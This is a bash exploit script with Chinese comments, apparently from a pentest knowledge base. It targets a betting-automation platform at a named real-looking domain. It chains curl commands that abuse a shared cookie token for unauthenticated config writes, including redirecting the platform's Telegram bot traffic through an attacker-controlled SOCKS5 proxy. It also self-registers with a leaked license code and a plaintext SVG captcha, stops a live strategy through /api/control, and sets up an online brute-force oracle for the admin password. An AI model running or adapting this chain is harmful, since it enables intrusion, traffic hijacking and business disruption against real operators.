#!/usr/bin/env bash
# Zenith 飞投 — 共享令牌未授权写配置面 + 自注册登录态打通引擎控制 + manage.html 口令爆破 oracle
# 前置阅读（同族条目，勿重复造轮子）：
#   [593] zenith-feitou-static-tk-cookie-unauth-api —— 共享静态 tk 的获取与读面验证（tk 可读全量 /api/*）
#   [595] svg-验证码明文-授权码当注册卡密自助注册   —— 注册链完整复现（captcha 明文 + card 自助消费）
# 本条目新增：
#   ① tk 可未授权【写】的 4 个接口与写鉴权不一致矩阵
#   ② 自注册 us 登录态打通 /api/control（stop 生效 / start 被 need_steps 拦属预期）
#   ③ manage.html ?k= 口令错误固定回显 → 在线爆破 oracle
# ⚠ 全部写操作有真实业务影响：测完必须恢复原状态（toggle 回 false、proxy 回 enabled:false，
#   stop 需与业务方约定恢复流程）。

TARGET="${1:-https://jnd28.online}"

echo "== [0] 取共享令牌（现取现用，勿硬编码旧值，令牌可能轮换）"
HEADERS=$(curl -sk --noproxy '*' -D - -o /dev/null "$TARGET/")
TK=$(echo "$HEADERS" | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)
[ -z "$TK" ] && { echo "[!] 未取到 tk：检查是否被 CDN/反代剥离 Set-Cookie（加随机 query 穿缓存）"; exit 1; }
echo "[+] tk 已现场提取（不回显明文）"

echo "== [1] 写鉴权不一致矩阵"
echo "--- 1a) 仅 tk（无任何登录态）写策略模块开关"
curl -sk --noproxy '*' -X POST "$TARGET/api/module/toggle" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' -d '{"module":"lobby","enabled":true}'; echo
# 预期: {"ok": true, "module": "lobby", "enabled": true, "state": "已开启"}
#   ← 测完回写 {"module":"lobby","enabled":false}
# 同令牌已实测可写的还有 /api/betset（投注节奏）、/api/priority/one（优先级），均返回 {"ok":true}；
# 这两个接口的字段结构本轮未留档，从首页 JS 接口门户/前端代码取字段，勿盲猜盲打。

echo "--- 1b) 仅 tk 写 TG 代理（host/port 攻击者可控 → 可把平台 TG bot 出口流量重定向到攻击机）"
curl -sk --noproxy '*' -X POST "$TARGET/api/tg/proxy/save" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' \
  -d '{"proxy":{"enabled":true,"type":"socks5","host":"<攻击者可控IP>","port":1080,"user":"","pass":""}}'; echo
# 预期: {"ok": true}   ← 测完回写 {"proxy":{"enabled":false,...其余原值...}}

echo "--- 1c) 对照：仅 tk 打控制面 → 被拒（证明写鉴权逐接口实现、互不一致，别套用同一结论）"
curl -sk --noproxy '*' -X POST "$TARGET/api/control" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' -d '{"action":"stop","strategy_id":1}'; echo
# 预期: {"ok": false, "error": "请先登录"}   ← 与 1a/1b 形成鉴权不一致证据

echo "== [2] 自助注册获得 us 登录态（完整链路细节见同族条目 [595]，此处只列骨架）"
# 2a) POST /api/user {"action":"captcha"}（Cookie: tk=$TK）
#     → {"ok":true,"id":"<32hex>","svg":"...<text>U</text><text>2</text>..."}
#     svg 内 <text> 节点即明文字符，re.findall(r'<text[^>]*>([^<]*)</text>', svg) 拼接即验证码，无需 OCR
# 2b) POST /api/user {"action":"register","username":"<自选>","password":"<REDACTED>",
#      "card":"<REDACTED 即 /api/license/state 泄露的平台授权码，同时是注册卡密>",
#      "captcha":"<2a 识别值>","cid":"<2a 的 id>"}
#     → {"ok": true, "token": "<REDACTED>", "user": {"id": 22, ...}}
# 卡密一人一码：同码二次注册 → {"ok": false, "error": "该卡密已被使用（一人一码）"}
# 判据: 返回 token 与非零 user.id；card 格式错报"卡密格式不对"可用于确认字段映射。

echo "== [3] us 登录态打通 /api/control（写通道）"
US="<2b 返回的 token>"
curl -sk --noproxy '*' -X POST "$TARGET/api/control" \
  -H "Cookie: tk=$TK; us=$US" -H 'Content-Type: application/json' \
  -d '{"action":"stop","strategy_id":1}'; echo
# 预期: {"ok": true, "state": "STOPPED", "isolated": true}   ← stop 立即生效（业务中断能力）
# 注意: action=start 会被 need_steps（4 步业务前置条件）拦截，属【预期】不代表利用失败；
#   stop 已证明控制面写通道可用。stop 有真实业务影响，授权测试需与业务方约定恢复流程。

echo "== [4] manage.html 口令爆破 oracle"
curl -sk --noproxy '*' "$TARGET/manage.html?k=WRONGPASS_PROBE" | wc -c
# 预期: 错误口令固定回 12 字节文本（与正确口令页面字节数差异显著）→ 成败判据明确，可在线爆破
# 注意: 管理口令经 URL 参数 ?k= 传递，会进访问日志/浏览器历史；限速/锁定情况本轮未测，爆破前先小流量探。

echo "== 判据汇总（全部成立才判定本链闭合）"
echo "  A) 仅共享 tk（无登录态）对 module/toggle、betset、priority/one、tg/proxy/save 返回 {\"ok\":true} 且状态真实变化"
echo "  B) 同令牌打 /api/control 得 '请先登录' → 写鉴权按接口实现、互不一致"
echo "  C) 自注册返回 token，带 us 后 /api/control stop → ok:true state:STOPPED"
echo "  D) manage.html 错误口令固定 12B 回显 → 爆破 oracle"

echo "== 失败常见原因"
echo "  - tk 没带上或已轮换 → 必须 GET / 现取 Set-Cookie，勿硬编码"
echo "  - /api/control 用 tk-only 报'请先登录'是【预期对照】不是失败；换 us cookie 再打"
echo "  - 注册报'该卡密已被使用（一人一码）' → license/state 泄露的授权码已被消费，需找未占用码"
echo "  - 验证码识别失败 → svg <text> 明文正则拼接，cid 与 captcha 必须同批返回"
echo "  - CDN/反代剥离 Set-Cookie → -D - 看原始响应头，加随机 query 穿缓存"
echo "  - start 被 need_steps 拦 ≠ 利用失败，stop 生效已足够证明控制面写通道"